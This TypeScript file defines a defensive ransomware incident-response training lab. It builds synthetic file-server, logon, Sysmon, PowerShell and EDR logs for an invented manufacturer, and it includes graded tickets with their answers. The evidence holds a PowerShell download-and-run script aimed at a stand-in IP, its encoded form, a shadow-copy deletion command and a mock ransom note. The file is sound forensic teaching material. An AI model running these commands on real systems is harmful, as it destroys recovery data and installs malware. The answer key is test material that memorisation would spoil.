import type { Project } from './types'

// Ransomware on the shared drive at Deccan Precision Castings, an invented manufacturer near Pune. No real malware:
// the logs only describe what ran. The evidence is generated the same way every time (seeded), so answers never
// change. scripts/check_projects.ts proves each ticket can be solved in the lab terminal with its `solve` command.

const P0_HOST = 'WS-ACC-07'
const P0_IP = '10.40.20.37'
const P0_USER = 'priya.joshi'
const H2_HOST = 'WS-ACC-03'
const H2_IP = '10.40.20.33'
const H2_USER = 'anil.more'
const PAYLOAD_IP = '198.51.100.23'
const DOC = 'Invoice_DEC-2026_8841.docm'
const N_P0 = 182
const N_H2 = 64
const VSS = 'vssadmin.exe delete shadows /all /quiet'

function rng(seed: number) {
  return () => {
    seed |= 0; seed = (seed + 0x6d2b79f5) | 0
    let t = Math.imul(seed ^ (seed >>> 15), 1 | seed)
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296
  }
}
const r = rng(20261211)
const pick = <T,>(xs: T[]) => xs[Math.floor(r() * xs.length)]
const int = (a: number, b: number) => a + Math.floor(r() * (b - a + 1))
const pad = (n: number) => String(n).padStart(2, '0')
const hms = (s: number) => `${pad(Math.floor(s / 3600))}:${pad(Math.floor(s / 60) % 60)}:${pad(s % 60)}`
const at = (h: number, m: number, s = 0) => h * 3600 + m * 60 + s
const ist = (t: number) => `2026-12-11 ${hms(t)}`
const utc = (t: number) => `2026-12-11 ${hms(t - 19800)}.${String(int(0, 999)).padStart(3, '0')}` // IST = UTC + 5:30

// PowerShell -EncodedCommand takes base64 of UTF-16LE text
const SCRIPT = `$u='http://${PAYLOAD_IP}/upd/svc.bin';$p="$env:PUBLIC\\svchelper.exe";Invoke-WebRequest -Uri $u -OutFile $p;Start-Process $p`
const ENC = btoa([...SCRIPT].map((c) => c + '\0').join(''))

const HOSTS: [string, string, string][] = [
  [P0_HOST, P0_IP, P0_USER], [H2_HOST, H2_IP, H2_USER], ['WS-ACC-05', '10.40.20.35', 'meena.kale'],
  ['WS-PUR-02', '10.40.21.12', 'rohit.patil'], ['WS-QA-04', '10.40.22.14', 'sana.shaikh'], ['WS-PRD-09', '10.40.23.19', 'ganesh.jadhav'],
  ['WS-HR-01', '10.40.24.11', 'neha.deshmukh'], ['WS-ENG-12', '10.40.25.22', 'vivek.kulkarni'],
]
const FOLDERS: Record<string, string[]> = {
  Accounts: ['2026\\Invoices\\INV-2026-%.pdf', '2026\\GST\\GSTR1_%.xlsx', 'Payables\\Vendor_payment_%.xlsx', 'Bank\\Reconciliation_%.xlsx'],
  Purchase: ['PO\\PO-2026-%.pdf', 'Quotes\\Quote_%.pdf', 'Vendors\\Vendor_master_%.xlsx'],
  Quality: ['Inspection\\IR-%.xlsx', 'Calibration\\Cal_cert_%.pdf', 'NCR\\NCR-%.docx'],
  Production: ['Plans\\Shift_plan_%.xlsx', 'Drawings\\DRG-%.pdf', 'Moulds\\Mould_life_%.xlsx'],
  HR: ['Attendance\\Muster_%.xlsx', 'Payroll\\Salary_%.xlsx', 'Policies\\Policy_%.docx'],
}
const share = (dept: string) => `\\\\FS01\\Shared\\${dept}\\${pick(FOLDERS[dept]).replace('%', String(int(100, 9999)))}`

// ---------------------------------------------------------------- /evidence/fs01/file_audit.csv
function fileAudit(): string {
  const ev: [number, string][] = []
  const row = (t: number, user: string, ip: string, op: string, path: string, newPath = '') =>
    ev.push([t, `${ist(t)},FS01,DECCAN\\${user},${ip},${op},${path},${newPath}`])
  // a normal working day
  for (let t = at(9, 5); t < at(18, 30); t += int(90, 300)) {
    const [, ip, user] = pick(HOSTS.slice(2))
    const dept = pick(Object.keys(FOLDERS)), p = share(dept)
    const op = pick(['Read', 'Read', 'Read', 'Write', 'Write', 'Create'])
    row(t, user, ip, op, p)
  }
  for (let t = at(9, 40); t < at(16, 30); t += int(1200, 2400)) row(t, P0_USER, P0_IP, pick(['Read', 'Write']), share('Accounts'))
  for (let t = at(10, 10); t < at(17, 0); t += int(1500, 3000)) row(t, H2_USER, H2_IP, pick(['Read', 'Write']), share('Production'))
  // ordinary renames by staff
  row(at(11, 14, 9), 'meena.kale', '10.40.20.35', 'Rename', '\\\\FS01\\Shared\\Accounts\\2026\\GST\\GSTR1_Nov_draft.xlsx', '\\\\FS01\\Shared\\Accounts\\2026\\GST\\GSTR1_Nov_final.xlsx')
  row(at(14, 2, 51), 'sana.shaikh', '10.40.22.14', 'Rename', '\\\\FS01\\Shared\\Quality\\NCR\\NCR-0412.docx', '\\\\FS01\\Shared\\Quality\\NCR\\NCR-0412_closed.docx')
  row(at(15, 30, 2), 'rohit.patil', '10.40.21.12', 'Write', '\\\\FS01\\Shared\\Purchase\\Stores\\Gate_pass_locked_cabinet.xlsx')
  // the encryption: rename every file it touches to .locked, drop a note per folder
  const encrypt = (start: number, n: number, user: string, ip: string, depts: string[]) => {
    let t = start
    for (let i = 0; i < n; i++) {
      const dept = depts[Math.floor((i / n) * depts.length)]
      const p = share(dept)
      row(t, user, ip, 'Rename', p, `${p}.locked`)
      if (i % 30 === 0) row(t, user, ip, 'Create', `\\\\FS01\\Shared\\${dept}\\README_RESTORE_FILES.txt`)
      t += int(1, 4)
    }
  }
  encrypt(at(17, 1, 20), N_P0, P0_USER, P0_IP, ['Accounts', 'Purchase', 'Quality'])
  encrypt(at(17, 41, 6), N_H2, H2_USER, H2_IP, ['Production', 'HR'])
  return 'TimeCreated,Server,User,ClientIP,Operation,Path,NewPath\n' + ev.sort((a, b) => a[0] - b[0]).map((x) => x[1]).join('\n') + '\n'
}

// ---------------------------------------------------------------- /evidence/fs01/security_4624.csv
function logons(): string {
  const ev: [number, string][] = []
  const row = (t: number, user: string, type: number, ip: string, ws: string, pkg: string) =>
    ev.push([t, `${ist(t)},4624,FS01.deccan.internal,${user},DECCAN,${type},${ip},${ws},${pkg}`])
  // morning: everyone maps the shared drive
  HOSTS.forEach(([host, ip, user], i) => row(at(9, 2 + i * 3, int(0, 59)), user, 3, ip, host, 'Kerberos'))
  for (let t = at(9, 30); t < at(18, 30); t += int(600, 1500)) { const [host, ip, user] = pick(HOSTS.slice(2)); row(t, user, 3, ip, host, 'Kerberos') }
  for (let t = at(9, 0); t < at(19, 0); t += 3600) row(t + int(0, 60), 'FS01$', 5, '-', '-', 'Negotiate')
  row(at(12, 30, 4), 'svc_backup', 3, '10.40.1.30', 'BKP01', 'Kerberos')
  // the malware maps the share again from the patient-zero host, then later from the second host
  row(at(17, 1, 4), P0_USER, 3, P0_IP, P0_HOST, 'NTLM')
  row(at(17, 40, 56), H2_USER, 3, H2_IP, H2_HOST, 'NTLM')
  // IT admin connects by Remote Desktop to look at the server after users complain (decoy)
  row(at(18, 22, 37), 'it.admin', 10, '10.40.5.5', 'IT-ADM-01', 'Negotiate')
  return 'TimeCreated,EventID,Computer,TargetUserName,TargetDomainName,LogonType,IpAddress,WorkstationName,AuthenticationPackageName\n' +
    ev.sort((a, b) => a[0] - b[0]).map((x) => x[1]).join('\n') + '\n'
}

// ---------------------------------------------------------------- /evidence/endpoints/sysmon_process.csv (Sysmon Event ID 1)
function sysmon(): string {
  const ev: [number, string][] = []
  const row = (t: number, host: string, user: string, parent: string, image: string, cmd: string) =>
    ev.push([t, `${utc(t)},${host}.deccan.internal,1,DECCAN\\${user},${parent},${image},${cmd}`])
  const W = 'C:\\Windows\\System32\\', PF = 'C:\\Program Files\\', OFF = 'C:\\Program Files\\Microsoft Office\\root\\Office16\\'
  const normal: [string, string, string][] = [
    ['C:\\Windows\\explorer.exe', `${PF}Google\\Chrome\\Application\\chrome.exe`, '"chrome.exe" --profile-directory=Default'],
    ['C:\\Windows\\explorer.exe', `${OFF}EXCEL.EXE`, '"EXCEL.EXE" "S:\\Accounts\\2026\\GST\\GSTR1_Nov_final.xlsx"'],
    ['C:\\Windows\\explorer.exe', `${OFF}WINWORD.EXE`, '"WINWORD.EXE" /n "S:\\Quality\\NCR\\NCR-0412.docx"'],
    [`${W}svchost.exe`, `${W}taskhostw.exe`, 'taskhostw.exe'],
    ['C:\\Windows\\explorer.exe', `${W}notepad.exe`, '"notepad.exe" C:\\Users\\Public\\todo.txt'],
    [`${W}svchost.exe`, `${W}SearchProtocolHost.exe`, '"SearchProtocolHost.exe" Global\\UsGthrFltPipeMssGthrPipe1'],
    ['C:\\Windows\\explorer.exe', `${OFF}OUTLOOK.EXE`, '"OUTLOOK.EXE"'],
    [`${PF}Google\\Chrome\\Application\\chrome.exe`, `${PF}Google\\Chrome\\Application\\chrome.exe`, '"chrome.exe" --type=renderer --lang=en-GB'],
  ]
  for (let t = at(9, 0); t < at(18, 30); t += int(240, 520)) { const [host, , user] = pick(HOSTS); const [pa, im, cmd] = pick(normal); row(t, host, user, pa, im, cmd) }
  // IT's daily inventory script: PowerShell, but launched by the management agent (decoy)
  HOSTS.forEach(([host], i) => row(at(10, 0, 5 + i * 7), host, 'SYSTEM', 'C:\\Windows\\CCM\\CcmExec.exe', `${W}WindowsPowerShell\\v1.0\\powershell.exe`, 'powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\IT\\scripts\\inventory.ps1'))
  // the infection chain, twice
  const chain = (t: number, host: string, user: string, folder: string) => {
    row(t, host, user, `${OFF}OUTLOOK.EXE`, `${OFF}WINWORD.EXE`, `"WINWORD.EXE" /n "C:\\Users\\${user}\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\${folder}\\${DOC}" /o ""`)
    row(t + 21, host, user, `${OFF}WINWORD.EXE`, `${W}WindowsPowerShell\\v1.0\\powershell.exe`, `powershell.exe -nop -w hidden -enc ${ENC}`)
    row(t + 34, host, user, `${W}WindowsPowerShell\\v1.0\\powershell.exe`, 'C:\\Users\\Public\\svchelper.exe', 'C:\\Users\\Public\\svchelper.exe')
    row(t + 390, host, user, 'C:\\Users\\Public\\svchelper.exe', `${W}cmd.exe`, `cmd.exe /c ${VSS}`)
    row(t + 391, host, user, `${W}cmd.exe`, `${W}vssadmin.exe`, VSS)
    row(t + 534, host, user, 'C:\\Users\\Public\\svchelper.exe', `${W}net.exe`, 'net.exe use S: \\\\10.40.1.10\\Shared')
  }
  chain(at(16, 52, 10), P0_HOST, P0_USER, 'X7K2Q9LM')
  chain(at(17, 32, 1), H2_HOST, H2_USER, '0PZ4R8TB')
  return 'UtcTime,Computer,EventID,User,ParentImage,Image,CommandLine\n' + ev.sort((a, b) => a[0] - b[0]).map((x) => x[1]).join('\n') + '\n'
}

// ---------------------------------------------------------------- /evidence/endpoints/powershell_4104.csv
function scriptBlocks(): string {
  const ev: [number, string][] = []
  const row = (t: number, host: string, text: string) => ev.push([t, `${ist(t)},${host}.deccan.internal,4104,${text}`])
  HOSTS.forEach(([host], i) => {
    const t = at(10, 0, 6 + i * 7)
    row(t, host, '$inv = Get-CimInstance Win32_ComputerSystem | Select-Object -Property Name')
    row(t + 1, host, 'Invoke-RestMethod -Uri http://10.40.1.30/inventory/upload -Method Post -Body ($inv | ConvertTo-Json)')
  })
  row(at(16, 52, 32), P0_HOST, SCRIPT)
  row(at(17, 32, 23), H2_HOST, SCRIPT)
  return 'TimeCreated,Computer,EventID,ScriptBlockText\n' + ev.sort((a, b) => a[0] - b[0]).map((x) => x[1]).join('\n') + '\n'
}

// ---------------------------------------------------------------- /evidence/edr/alerts.csv
function edrAlerts(): string {
  const ev: [number, string][] = []
  const row = (t: number, host: string, user: string, sev: string, rule: string, proc: string) =>
    ev.push([t, `${ist(t)},${host},${user},${sev},${rule},${proc},detected (policy: audit only)`])
  row(at(9, 47, 12), 'WS-ENG-12', 'vivek.kulkarni', 'Low', 'Potentially unwanted app: browser toolbar', 'setup_pdfconvert.exe')
  row(at(11, 3, 40), 'WS-PRD-09', 'ganesh.jadhav', 'Low', 'Removable USB storage mounted', 'explorer.exe')
  row(at(13, 26, 5), 'WS-HR-01', 'neha.deshmukh', 'Informational', 'Macro-enabled document opened from trusted share', 'EXCEL.EXE')
  row(at(15, 12, 44), 'WS-QA-04', 'sana.shaikh', 'Low', 'Unsigned driver installed', 'drvinst.exe')
  const chain = (t: number, host: string, user: string) => {
    row(t + 21, host, user, 'High', 'Office application spawned PowerShell', 'WINWORD.EXE > powershell.exe')
    row(t + 22, host, user, 'Medium', 'Encoded PowerShell command line', 'powershell.exe')
    row(t + 35, host, user, 'Medium', 'Unsigned executable run from C:\\Users\\Public', 'svchelper.exe')
    row(t + 391, host, user, 'High', 'Volume shadow copy deletion', 'vssadmin.exe')
    row(t + 600, host, user, 'Critical', 'Mass file rename over SMB (ransomware behaviour)', 'svchelper.exe')
  }
  chain(at(16, 52, 10), P0_HOST, P0_USER)
  chain(at(17, 32, 1), H2_HOST, H2_USER)
  return 'TimeIST,Host,User,Severity,Rule,Process,Action\n' + ev.sort((a, b) => a[0] - b[0]).map((x) => x[1]).join('\n') + '\n'
}

const NOTE = `!!! YOUR FILES ARE LOCKED !!!

All documents on this network have been encrypted and renamed to .locked.
Do not rename them. Do not use recovery tools. You will damage them.

To get the decryption tool, write to restore-desk@unlock-helpdesk.example
with your ID: DPC-7741-Q9
You have 72 hours. After that the price doubles.

[TRAINING LAB: this note is invented and harmless. Real ransom notes look like this.]
`

const README = `DECCAN PRECISION CASTINGS - INCIDENT RESPONSE (read-only lab)

Friday 11 December 2026. At 18:05 staff reported files on the S: drive (\\\\FS01\\Shared) renamed to .locked.
IT disconnected FS01's share at 18:31. Evidence exported for you:

  /evidence/fs01/file_audit.csv          file server audit log (time in IST)
  /evidence/fs01/security_4624.csv       successful logons on FS01 (Security event 4624, IST)
  /evidence/fs01/Shared/Accounts/README_RESTORE_FILES.txt   ransom note found in the share
  /evidence/endpoints/sysmon_process.csv Sysmon Event ID 1 (process creation) from workstations.
                                         NOTE: Sysmon UtcTime is UTC. IST = UTC + 5:30
  /evidence/endpoints/powershell_4104.csv PowerShell script block logging (event 4104, IST)
  /evidence/edr/alerts.csv               EDR alerts (the EDR policy was still in audit-only mode)

Hosts: FS01 = 10.40.1.10 (file server)   BKP01 = 10.40.1.30 (backup / inventory server)
Workstations: WS-ACC-xx accounts, WS-PUR purchase, WS-QA quality, WS-PRD production, WS-HR, WS-ENG
Domain: DECCAN (deccan.internal)

Everything here is a training lab: the company, people, addresses and domains are invented, and no real malware is involved.
`

const PLAYBOOK = `RANSOMWARE - FIRST HOUR
1. Scope: which hosts and accounts are touching the shares? (file audit log, logons)
2. Contain: network-isolate infected hosts (EDR isolation, keep them powered ON), disable the accounts used,
   take affected shares offline or read-only.
3. Preserve: memory and disk images of patient zero, export logs before they roll over.
4. Find the way in: first suspicious process, the file or email that started it, download servers.
5. Recover from known-good OFFLINE backups after the attacker's access is removed.
6. Report: CERT-In within 6 hours of noticing; inform management, legal, insurer. Do not contact or pay the attackers.
`

export const DEF_RANSOMWARE_FILESERVER: Project = {
  id: 'def-ransomware-fileserver',
  field: 'cyber',
  category: 'defence',
  reportName: 'Incident report',
  date: 'Fri Dec 11 19:05:12 IST 2026',
  where: {
    who: 'Incident responders (DFIR) in a company\'s security team, at an MSSP on retainer, or at a consultancy called in by the cyber insurer. In smaller firms the IT manager does the first hour with a responder on the phone.',
    when: 'The moment files start changing extension or a ransom note appears, or when the EDR fires "mass file rename" or "shadow copy deletion". Every minute counts because encryption is still running.',
    why: [
      'Ransomware stops production: a manufacturer without drawings, POs and shift plans cannot run the plant, and costs mount by the hour.',
      'Scoping correctly (patient zero, accounts, other infected hosts) is what stops reinfection when you restore. Restoring while the attacker still has a way in just loses the backups too.',
      'Ransomware is on CERT-In\'s list of incidents to report within 6 hours of noticing (directions of 28 April 2022), and if personal data such as payroll was touched, DPDP Act 2023 duties apply.',
      'Good evidence (logs, timeline, images) is needed for the insurer, for law enforcement and to prove which data was or was not taken.',
    ],
  },
  role: 'Incident Responder',
  title: 'Friday evening: everything is .locked',
  company: 'Deccan Precision Castings',
  summary: 'Files on a factory\'s shared drive are being renamed to .locked. Use file-server audit logs, Windows logon events, Sysmon and PowerShell logs to find patient zero, how it started and how far it spread, then lead the response.',
  minutes: 60,
  premium: true,
  host: 'ir-ws-01',
  user: 'responder',
  brief: [
    'You are the on-call incident responder for Deccan Precision Castings, an invented automotive parts foundry in Chakan, near Pune, with about 350 staff. At 18:05 on Friday the accounts team called IT: every file on the shared S: drive had a new .locked extension, and a README_RESTORE_FILES.txt had appeared in every folder.',
    'IT took the share offline at 18:31 and exported logs from the file server FS01, the workstations\' Sysmon and PowerShell logs and the EDR console. You have them in a read-only terminal. Work the tickets in order: each answer narrows the next question.',
    'At the end you get an incident report built from your answers.',
  ],
  team: [
    { name: 'Sameer Kulkarni', role: 'IT manager' },
    { name: 'Aditi Bhosale', role: 'IR lead (MSSP)' },
    { name: 'Rajesh Pawar', role: 'Plant head' },
  ],
  files: {
    '/home/responder/README.txt': README,
    '/home/responder/playbooks/ransomware-first-hour.txt': PLAYBOOK,
    '/evidence/fs01/file_audit.csv': fileAudit(),
    '/evidence/fs01/security_4624.csv': logons(),
    '/evidence/fs01/Shared/Accounts/README_RESTORE_FILES.txt': NOTE,
    '/evidence/endpoints/sysmon_process.csv': sysmon(),
    '/evidence/endpoints/powershell_4104.csv': scriptBlocks(),
    '/evidence/edr/alerts.csv': edrAlerts(),
  },
  tickets: [
    {
      id: 'IR-401', level: 'Easy', from: 'Aditi (IR lead)', title: 'Patient zero',
      body: ['First question in any ransomware case: where did the encryption come from? The file server only sees the client\'s IP address.', 'Find the FIRST rename to .locked in /evidence/fs01/file_audit.csv, then work out the host name of the machine with that IP (FS01\'s logon events record the workstation name).'],
      answer: { kind: 'text', placeholder: 'host name', accept: [P0_HOST],
        near: [{ answer: P0_IP, says: 'That is the right machine\'s IP address. What is its host name? Search security_4624.csv for that IP.' }, { answer: H2_HOST, says: 'That host encrypted files too, but later. Which one renamed first?' }, { answer: 'FS01', says: 'FS01 is the file server being encrypted. Which client did the renaming?' }] },
      hints: ['grep "\\.locked" /evidence/fs01/file_audit.csv | head -3 shows the first renames; the 4th column is the client IP.',
        `Then look the IP up in the logon events: grep ${P0_IP} /evidence/fs01/security_4624.csv`],
      solve: `grep ${P0_IP} /evidence/fs01/security_4624.csv`,
      review: `Right: ${P0_HOST}, a workstation in Accounts. A key point: the file server is the victim, not the source. Ransomware usually runs on a workstation and encrypts the share over SMB, so shutting down the file server alone does not stop it. You also saw a second address in the renames later on; we will come back to that.`,
      report: `Patient zero: ${P0_HOST} (${P0_IP}) made the first .locked rename on FS01 at 17:01:20 IST.`,
    },
    {
      id: 'IR-402', level: 'Easy', from: 'Aditi (IR lead)', title: 'Which account?',
      body: ['The renames ran with someone\'s domain account. Which account did the first renames use? (user name, with or without DECCAN\\)'],
      answer: { kind: 'text', placeholder: 'user name', accept: [P0_USER, `deccan\\${P0_USER}`],
        near: [{ answer: H2_USER, says: 'That account renamed files too, starting 40 minutes later from another host. Who came first?' }, { answer: 'it.admin', says: 'it.admin logged on to FS01 by Remote Desktop after users complained. Look at who did the renames.' }] },
      hints: ['The 3rd column of file_audit.csv is the user.', 'grep "\\.locked" /evidence/fs01/file_audit.csv | head -1'],
      solve: 'grep "\\.locked" /evidence/fs01/file_audit.csv | head -1',
      review: `${P0_USER}. This does not mean Priya did it: malware runs with the rights of the user who started it, and her account could write to Accounts, Purchase and Quality, so all of that was encrypted. That is why least privilege on shares matters so much: an accounts clerk with write access to every department turns one infection into a company-wide outage.`,
      report: `The encryption ran under the domain account DECCAN\\{answer}; the account must be disabled and its password reset.`,
    },
    {
      id: 'IR-403', level: 'Easy', from: 'Sameer (IT manager)', title: 'How many files?',
      body: ['Rajesh from the plant is asking how bad it is. How many files on FS01 were renamed to .locked in total (from all hosts)?'],
      answer: { kind: 'text', placeholder: 'a number', accept: [String(N_P0 + N_H2)],
        near: [{ answer: String(N_P0 + N_H2 + 1), says: 'One extra line matched: a normal file with "locked" in its name. Count only renames to .locked.' },
          { answer: String(N_P0), says: 'That is only the first host. Another host joined in later.' }] },
      hints: ['grep -c counts lines. Make the pattern specific: the operation must be Rename and the new name must end in .locked.', 'grep -c "Rename.*\\.locked" /evidence/fs01/file_audit.csv'],
      solve: 'grep -c "Rename.*\\.locked" /evidence/fs01/file_audit.csv',
      review: `${N_P0 + N_H2} files: ${N_P0} from ${P0_HOST} and ${N_H2} from ${H2_HOST}, so this is not one infected PC. A careless grep locked would have counted Purchase\'s Gate_pass_locked_cabinet.xlsx too. In real cases the count runs to hundreds of thousands, and the list of renamed paths becomes your restore list.`,
      report: `{answer} files on \\\\FS01\\Shared were renamed to .locked (${N_P0} from ${P0_HOST}, ${N_H2} from ${H2_HOST}), across Accounts, Purchase, Quality, Production and HR.`,
    },
    {
      id: 'IR-404', level: 'Medium', from: 'Aditi (IR lead)', title: 'How did it reach the server?',
      body: ['Look at /evidence/fs01/security_4624.csv. Find the logon on FS01 from patient zero just before the renames began (around 17:01).', 'What logon type (the number) did it use?'],
      answer: { kind: 'text', placeholder: 'logon type number', accept: ['3', 'type 3', 'logon type 3', '3 (network)', 'network'],
        near: [{ answer: '10', says: 'Type 10 (RemoteInteractive, Remote Desktop) is it.admin checking the server later. Look at patient zero\'s logon.' }, { answer: '2', says: 'Type 2 is someone typing at the server\'s own console. Check the LogonType column for patient zero\'s row.' }, { answer: '5', says: 'Type 5 is a service starting. Check patient zero\'s row.' }] },
      hints: ['The columns are listed in the first line of the file. LogonType is the 6th.', `grep "17:0" /evidence/fs01/security_4624.csv | grep ${P0_IP}`],
      solve: `grep "17:0" /evidence/fs01/security_4624.csv | grep ${P0_IP}`,
      review: 'Type 3 is a network logon: exactly what mapping a share over SMB looks like, the same as every user\'s normal drive access that morning. That is why ransomware over shares blends in. What stands out is the timing, the NTLM package (the malware mapped the share by IP address, while her morning logon used Kerberos) and what came after. No one logged on to the server interactively; the attacker never needed to.',
      report: `${P0_HOST} reached FS01 with a logon type {answer} (network, SMB) session as ${P0_USER} at 17:01:04, seconds before the renames began.`,
    },
    {
      id: 'IR-405', level: 'Medium', from: 'Aditi (IR lead)', title: 'How did it start?',
      body: ['Now go to patient zero itself. /evidence/endpoints/sysmon_process.csv has Sysmon Event ID 1 (process creation) with parent and command line. Remember: UtcTime is UTC.', `What is the name of the file Priya opened that started the chain on ${P0_HOST}?`],
      answer: { kind: 'text', placeholder: 'file name', accept: [DOC],
        near: [{ answer: 'svchelper.exe', says: 'That is the payload, launched later by PowerShell. What did the user open first?' }, { answer: 'powershell.exe', says: 'PowerShell was started by something. Look at its parent and at that process\'s command line.' }, { answer: 'NCR-0412.docx', says: 'That is a normal document opened from the share. Look for a macro-enabled file opened from Outlook.' }] },
      hints: ['Office should almost never start PowerShell. grep "WINWORD.EXE,C:" shows processes whose PARENT is Word.',
        `Look at what Word itself was opening just before: grep ${P0_HOST} /evidence/endpoints/sysmon_process.csv | grep WINWORD`],
      solve: `grep ${P0_HOST} /evidence/endpoints/sysmon_process.csv | grep WINWORD`,
      review: 'A .docm (macro-enabled Word document) opened straight from an Outlook attachment folder, and 21 seconds later Word started a hidden PowerShell with an encoded command. Office spawning a shell is one of the most reliable signs of a malicious document. Defences: block macros in files from the internet (Microsoft now does this by default for Office), attack surface reduction rules that stop Office creating child processes, and an EDR that is set to block, not just audit.',
      report: `Initial access: ${P0_USER} opened the email attachment {answer} at 16:52:10 IST; Word started a hidden, encoded PowerShell command (Sysmon Event ID 1).`,
    },
    {
      id: 'IR-406', level: 'Medium', from: 'Sameer (IT manager)', title: 'Can we roll back?',
      body: ['My first thought was Windows "Previous Versions". But the EDR shows an alert about shadow copies. What exact command did the malware run on patient zero to delete them? (the vssadmin command line)'],
      answer: { kind: 'text', placeholder: 'command line', accept: [VSS, 'vssadmin delete shadows /all /quiet', 'cmd.exe /c vssadmin.exe delete shadows /all /quiet'],
        near: [{ answer: 'vssadmin.exe', says: 'Right program. Give the whole command line, with its arguments.' }] },
      hints: ['grep -i vssadmin /evidence/endpoints/sysmon_process.csv', 'Use the CommandLine column (the last one) of the vssadmin.exe row for the patient-zero host.'],
      solve: `grep -i vssadmin /evidence/endpoints/sysmon_process.csv | grep ${P0_HOST}`,
      review: 'Deleting shadow copies is a standard ransomware step (MITRE ATT&CK T1490, Inhibit System Recovery) so victims cannot roll back for free. Note where it ran: on the workstations, which removes their local snapshots. FS01\'s own snapshots are on the server, so check them, but do not count on them. Offline backups that malware cannot reach are what really saves you. Shown here as evidence only.',
      report: 'Both infected workstations ran "{answer}" a few minutes after infection to remove local shadow copies (T1490).',
    },
    {
      id: 'IR-407', level: 'Hard', from: 'Aditi (IR lead)', title: 'Where did the payload come from?',
      body: ['The PowerShell command was base64-encoded (UTF-16), so it is hard to read in Sysmon. Luckily PowerShell script block logging was on: /evidence/endpoints/powershell_4104.csv has the script as PowerShell saw it.', 'From which external IP address did the script download the payload? I want it blocked and shared with CERT-In.'],
      answer: { kind: 'text', placeholder: 'IP address', accept: [PAYLOAD_IP],
        near: [{ answer: '10.40.1.30', says: 'That is our own inventory server, used by IT\'s daily script. Look at the script that ran at 16:52 on patient zero.' }] },
      hints: ['Event 4104 records the text of each script block. Filter to patient zero around 16:52.', `grep ${P0_HOST} /evidence/endpoints/powershell_4104.csv | grep -i "http"`],
      solve: `grep ${P0_HOST} /evidence/endpoints/powershell_4104.csv | grep -i "Invoke-WebRequest"`,
      review: `The script downloaded svc.bin from ${PAYLOAD_IP}, saved it as C:\\Users\\Public\\svchelper.exe and ran it. That IP goes on the block list at the firewall and proxy, into the CERT-In report, and into a search across all hosts: any other machine that contacted it is also infected. Script block logging is cheap to turn on and repeatedly turns a mystery blob into a readable script.`,
      report: `The macro's PowerShell downloaded the payload from http://{answer}/upd/svc.bin and ran it as C:\\Users\\Public\\svchelper.exe (PowerShell event 4104). Same chain on ${H2_HOST} at 17:32.`,
    },
    {
      id: 'IR-408', level: 'Hard', from: 'Rajesh (plant head)', title: 'What do we do now?',
      body: ['It is 19:10. Two workstations are infected, 246 files are locked, the plant has a Saturday shift. Someone suggests paying, someone else wants to reboot everything. What is the right plan?'],
      answer: { kind: 'choice', options: [
        { text: 'Pay the ransom quickly so the Saturday shift can work.', why: 'Paying gives no guarantee of a working decryptor or that data was not stolen, funds the next attack, and the attacker\'s way in is still open. Recovery has to come from backups.' },
        { text: 'Reboot every PC and server to stop the encryption, then run a full antivirus scan.', why: 'Rebooting wipes memory evidence (and sometimes keys), the malware may restart at boot, and the accounts and download server are still live. Isolation stops the spread without destroying evidence.' },
        { text: `Network-isolate ${P0_HOST} and ${H2_HOST} (keep them powered on), disable both accounts, keep the share offline, block ${PAYLOAD_IP}, preserve memory and logs, purge the phishing email and hunt for other hosts that contacted the IP. Then restore from offline backups once clean, and report to CERT-In within 6 hours of noticing.`, right: true, why: 'This contains every known route (hosts, accounts, download server, email), keeps evidence for the investigation and insurer, and recovers from backups the malware could not touch. Reporting is a legal duty in India.' },
        { text: 'Restore the share from FS01\'s Previous Versions right now and let everyone get back to work.', why: 'The infected hosts and accounts are still active and would encrypt the restored files again. Contain first, then restore.' },
      ] },
      hints: ['Contain, preserve evidence, eradicate, recover, report. Which option does all of those without destroying evidence?', 'Which option still leaves the infected machines able to write to the share?'],
      review: 'This matches CISA\'s #StopRansomware guide: isolate affected systems (power down only if you cannot disconnect them), preserve evidence, restore from offline backups once the threat is removed, and do not rely on paying. In India, report to CERT-In within 6 hours of noticing; ransomware and malicious code attacks are on its list. Afterwards: block macros from the internet, switch the EDR to block mode, tighten share permissions and test offline restores regularly.',
      report: `Response: isolated ${P0_HOST} and ${H2_HOST} while powered on, disabled DECCAN\\${P0_USER} and DECCAN\\${H2_USER}, kept FS01's share offline, blocked ${PAYLOAD_IP}, preserved memory and logs, purged the phishing email, hunted for other contacts with the IP, restored from offline backups after eradication, and reported to CERT-In within 6 hours.`,
    },
  ],
  skills: [
    { label: 'Glossary: incident response', href: '#term-incident-response' },
    { label: 'Glossary: malware', href: '#term-malware' },
    { label: 'Glossary: chain of custody', href: '#term-chain-of-custody' },
    { label: 'Glossary: least privilege', href: '#term-least-privilege' },
    { label: 'Base64 by hand (challenge)', href: '#c-cyber-base64-by-hand' },
  ],
  debrief: [
    'Ransomware on a file server usually runs on a workstation. The server\'s audit log gives you the client IP, the logon events give you the host name, and the host\'s own logs give you the story.',
    'Join logs across sources and watch the clocks: the file server and PowerShell logs were in IST, Sysmon in UTC. A five and a half hour mistake can send a whole timeline in the wrong direction.',
    'Most of this was preventable with settings that already exist: macros blocked from the internet, an EDR in block mode, least-privilege share permissions, and offline backups that are tested.',
  ],
  refs: [
    { label: 'Microsoft Learn: 4624(S) An account was successfully logged on (logon types)', url: 'https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4624' },
    { label: 'Microsoft Learn: Sysmon (Event ID 1: process creation)', url: 'https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon' },
    { label: 'Microsoft Learn: about_Logging_Windows (script block logging, event 4104)', url: 'https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows' },
    { label: 'MITRE ATT&CK T1490: Inhibit System Recovery', url: 'https://attack.mitre.org/techniques/T1490/' },
    { label: 'MITRE ATT&CK T1486: Data Encrypted for Impact', url: 'https://attack.mitre.org/techniques/T1486/' },
    { label: 'CISA #StopRansomware Guide', url: 'https://www.cisa.gov/stopransomware/ransomware-guide' },
  ],
}
